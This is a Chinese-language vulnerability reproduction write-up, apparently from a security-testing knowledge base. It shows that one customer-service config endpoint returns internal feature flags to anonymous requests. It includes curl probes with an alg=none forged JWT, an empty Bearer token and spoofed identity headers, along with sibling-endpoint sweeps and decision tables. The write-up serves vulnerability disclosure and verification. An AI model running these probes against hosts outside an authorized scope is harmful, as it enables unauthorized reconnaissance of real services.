# `/priapi/v1/assistant/config` 零鉴权泄露客服/工单子系统功能开关

## 一句话
`GET /priapi/v1/assistant/config` 不需要任何凭据即返回 `200` + `code:0` + `data.features`（11 条内部功能开关）。同一 `/priapi/v1/assistant/*` 前缀下其余端点统一 `404 + code 7002 Failed to authenticate user` —— 这是**单端点漏挂鉴权**，不是整条上游无鉴权，也不是全站鉴权失效。

## 前置条件
- 零账号 / 零 Cookie / 零 Token。
- 目标 443 可达；`curl -sk --noproxy '*'` 直连（走平台代理会改写响应，是本类最常见假阴性）。
- 串行 ≥3s，全程只读 GET。

## 步骤

### 0) 鉴权基线（先证明"鉴权机制在位"，否则后面结论不可信）
```bash
H='https://<host>'
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' "$H/priapi/v5/account/config"
```
期望：`401 / ~108B`
```json
{"code":401,"data":{},"detailMsg":"","error_code":"401","error_message":"Unauthorized","msg":"Unauthorized"}
```

### 1) 主判据：零鉴权读功能开关
```bash
curl -sk --noproxy '*' -D - "$H/priapi/v1/assistant/config"
```
期望：`200` + `application/json` + `~366B`
```json
{"code":0,"msg":"","error_code":"0","error_message":"","detailMsg":"","data":{"features":[
  "intent_route_v2","app_experience_project1","app_recommendationcard_disposalcenter_frozen",
  "growth_risk_automation","auto_refund_automation","session_csat_uiux_v2","app_experience_project2B",
  "ticket_center_v2","ticket_polling","cs_agent_single_media","cs_agent_multi_media"]}}
```
语义：泄露的是**运营侧能力面**（工单中心 v2、工单轮询、自动退款、增长风控自动化、单/多媒体客服会话），可直接指示后台在用的工单/退款接口族。

### 2) 契约对照：证明该端点根本不消费凭据
```bash
curl -sk --noproxy '*' "$H/priapi/v1/assistant/config" | sha256sum                       # 无 Authorization
curl -sk --noproxy '*' -H 'Authorization: Bearer ' "$H/priapi/v1/assistant/config" | sha256sum          # 空 Bearer
curl -sk --noproxy '*' -H 'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwidWlkIjoiMSJ9.' \
     "$H/priapi/v1/assistant/config" | sha256sum                                          # alg=none 伪 JWT
```
三次 sha256 **逐字节相同** ⇒ 既不是"恰好命中某条匿名白名单"，也不是"某个 token 放宽了限制"。

### 3) 关键对照：同前缀兄弟端点强制鉴权
```bash
for p in session message order upload file faq tenant; do
  curl -sk --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}B\n" "$H/priapi/v1/assistant/$p"
done
```
期望：全部 `404 / 140B`，body 同 sha：
```json
{"code":7002,"msg":"Failed to authenticate user","error_code":"7002","error_message":"Failed to authenticate user","detailMsg":"","data":{}}
```
⇒ 排除"整条上游都无鉴权"的误读。

### 4) 身份头不被信任（排除"传个 uid 就进去了"的幻想）
```bash
curl -sk --noproxy '*' -H 'x-user-id: 1' -H 'x-uid: 1' -H 'x-boss-user: 1' -H 'x-forwarded-user: 1' \
  "$H/priapi/v1/assistant/unread-message-count" | sha256sum
```
与无头基线同 sha ⇒ 身份头不参与鉴权，别在这上面耗时间。

## 判据表
| 观测 | 结论 |
|---|---|
| `/priapi/v1/assistant/config` 200 + code:0 + features 数组 | 匿名可读内部功能开关 |
| 无 token / 空 Bearer / alg=none 三种取回逐字节同 sha | 端点不解析凭据，非白名单偶然命中 |
| 同前缀 `/session` `/message` `/order` `/upload` `/file` `/faq` `/tenant` 统一 404+7002 | 单端点缺陷，不是上游整体无鉴权 |
| `/priapi/v5/account/config` 401 | 站点鉴权机制正常（可信基线） |
| 身份头不改变响应 | 无身份头伪造面 |

## 归属边界（必须做的一步，否则结论可能错级）
白标/镜像站很可能**直接反代上游官方实现**。落结论前与被代理官方站做同条件 A/B：同 path、同 UA、同 Accept-Language，比 `content-length` 与 body 的 sha256。
- 若官方站同样 `200` 且 `features` 相同 ⇒ 降级为「上游官方侧配置泄露」，**不要**写成运营方自有面。
- 若官方站 404/401 而镜像站 200 ⇒ 才可归因为该部署的配置缺陷。
本条实测时未向官方站发包（受意图范围限制），因此只断言「in-scope 主机上该端点无凭据可读」，不做归属判定。

## 影响边界
- 已证实：零凭据读取 feature flag 全量列表。
- 未证实：这些开关对应的接口是否可被匿名调用（feature flag ≠ 功能可用）。它提供的是**定向情报**（哪些接口族存在、哪些能力在用），不是越权本身。别把 `auto_refund_automation: true` 写成"可自动退款"。

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| `404 / 25B {"message":"Not Found"}` | 打到边缘层 404（Host/SNI 不对，或该前缀不在网关路由） |
| `61~63KB text/html` | SSR 模板兜底：该前缀未命中网关路由，返回前端首页 |
| `111B` + 响应头 `x-brokerid: 0` | 网关 503 无可用 upstream（前缀存在但后端没起来），不是鉴权结论 |
| `404 / 140B` + `code 7002` | 兄弟端点，正常强制鉴权；不要当成"端点不存在" |
| `200` 但 features 为空或缺 `data` | 版本差异或功能未启用，以实际响应体为准，别套本条判据 |
| 请求走代理后全 404/超时 | 必须 `--noproxy '*'` 直连，或用 `--resolve` 钉边缘 IP |